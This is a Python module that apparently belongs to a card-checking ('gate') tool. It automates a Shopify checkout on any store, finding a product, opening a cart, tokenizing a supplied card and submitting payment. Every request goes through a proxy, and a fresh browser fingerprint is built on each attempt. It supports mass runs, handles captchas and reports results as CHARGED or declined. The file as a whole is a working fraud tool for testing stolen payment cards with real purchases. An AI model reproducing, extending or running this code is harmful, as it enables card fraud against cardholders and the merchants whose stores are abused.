import asyncio

from app.core import result as R
from app.gates import gate
from app.gates.shopify import address as ADDR
from app.gates.shopify import discover as DISC
from app.gates.shopify import fingerprint as FP
from app.gates.shopify import payment as PAY
from app.gates.shopify import proposal as PROP
from app.gates.shopify import session as SESS
from app.gates.shopify import submit as SUB
from app.gates.shopify import verdict as V


def _store(req):
    raw = (req.site or "").strip()
    if raw:
        if not raw.startswith(("http://", "https://")):
            raw = "https://" + raw
        host = raw.replace("https://", "").replace("http://", "").split("/")[0]
        return "https://" + host
    return ""


async def _walk(store, req, fp, proxy, variant=None, price=None):
    if not variant:
        price, variant, source = await DISC.product(store, proxy, fp)
        if not variant:
            return R.SITE_UNREACHABLE
    cart = await SESS.open_checkout(store, variant, proxy, fp)
    if cart["out_of_stock"]:
        return R.RESTRICTED_CARD if False else "OUT_OF_STOCK"
    if not cart["session_token"]:
        return R.SESSION_EMPTY
    if not cart["queue_token"]:
        return R.SESSION_EMPTY
    if not cart["checkout_url"] or not cart["checkout_token"]:
        return R.SESSION_EMPTY

    token = cart["checkout_token"]
    referer = cart["checkout_url"]
    currency = cart["currency"] or "USD"
    addr = ADDR.build(currency, store, cart["country_code"])

    variant_gid = cart["variant_gid"] or ("gid://shopify/ProductVariant/" + variant)
    variables = PROP.base_variables(variant, cart["stable_id"], price, currency, cart["queue_token"])
    payload = await PROP.run(store, token, cart["session_token"], fp, variables, proxy, referer)
    if payload is None:
        return R.PROPOSAL_FAILED
    state = PROP.extract(payload)
    if not state["seller"]:
        return R.PROPOSAL_FAILED
    state["session_token"] = cart["session_token"]
    state["price"] = price
    state["pay_total"] = state.get("running_total")
    if state["queue_token"]:
        variables["queueToken"] = state["queue_token"]
        state["queue_token"] = state["queue_token"]
    if state["checkpoint"]:
        variables["checkpointData"] = state["checkpoint"]
    handle = ((state.get("delivery_line") or {}).get("deliveryStrategy") or {}).get("handle")
    if state["needs_shipping_poll"] and state.get("poll_task") and not handle:
        state = await PROP.poll_shipping(
            store, token, cart["session_token"], fp, variables, state, proxy, referer
        )
        state["session_token"] = cart["session_token"]
        state["price"] = price
        state["pay_total"] = state.get("running_total")
        if state.get("queue_token"):
            variables["queueToken"] = state["queue_token"]

    if not cart["signature"]:
        return R.NO_SIGNATURE
    token_id = await PAY.tokenize(store, req.card, cart["signature"], fp, proxy)
    if not token_id:
        return R.PROCESSING_ERROR

    submit_input = PAY.build(state, addr, token_id, currency, variant, state.get("needs_shipping", True))
    variables["input"] = submit_input
    receipt, typename = await SUB.send(
        store, token, cart["session_token"], fp, variables, proxy, referer
    )
    if receipt is None:
        return R.SUBMIT_FAILED
    if isinstance(receipt, dict) and receipt.get("__errors__"):
        codes = " ".join(str(e.get("code") or "") for e in receipt["__errors__"]).upper()
        if "CAPTCHA" in codes:
            return V.captcha_verdict()
        return R.SUBMIT_FAILED

    final = await SUB.poll(store, token, cart["session_token"], fp, receipt, proxy, referer)
    if final is None:
        return R.PROCESSING_ERROR
    if "CAPTCHA" in str(final).upper():
        return V.captcha_verdict()
    if V.processed(final):
        return {"Result": R.CHARGED, "Response": "Payment Paid"}
    if V.failed(final):
        return V.failed_verdict(final)
    if V.action(final):
        return V.action_verdict(final)
    if V.processing(final):
        return R.PROCESSING_ERROR
    return R.PROCESSING_ERROR


def _variant_param(req):
    value = (req.params.get("variant") or req.params.get("variant_id") or "").strip()
    if not value:
        return None
    return value.rsplit("/", 1)[-1]


def _price_param(req):
    value = (req.params.get("price") or "").strip()
    if not value:
        return None
    try:
        return value
    except ValueError:
        return None


@gate("shopify", "Shopify", category="charge", price=None, mass=True, timeout=120.0)
async def shopify(req):
    store = _store(req)
    if not store:
        return R.SITE_UNREACHABLE
    proxy = req.proxy.url if req.proxy else None
    pinned_variant = _variant_param(req)
    pinned_price = _price_param(req) or req.price
    last = R.PROCESSING_ERROR
    attempts = 1 if str(req.params.get("fast") or "").strip().lower() in ("1", "true", "yes", "on") else 2
    for attempt in range(attempts):
        fp = FP.build()
        try:
            outcome = await _walk(store, req, fp, proxy, pinned_variant, pinned_price)
        except Exception:
            outcome = R.PROCESSING_ERROR
        if isinstance(outcome, dict):
            return outcome
        if outcome not in (
            R.PROCESSING_ERROR,
            R.SESSION_EMPTY,
            R.PROPOSAL_FAILED,
            R.SUBMIT_FAILED,
            R.SITE_UNREACHABLE,
        ):
            return outcome
        last = outcome
        if attempt + 1 < attempts:
            await asyncio.sleep(0.4)
    return last
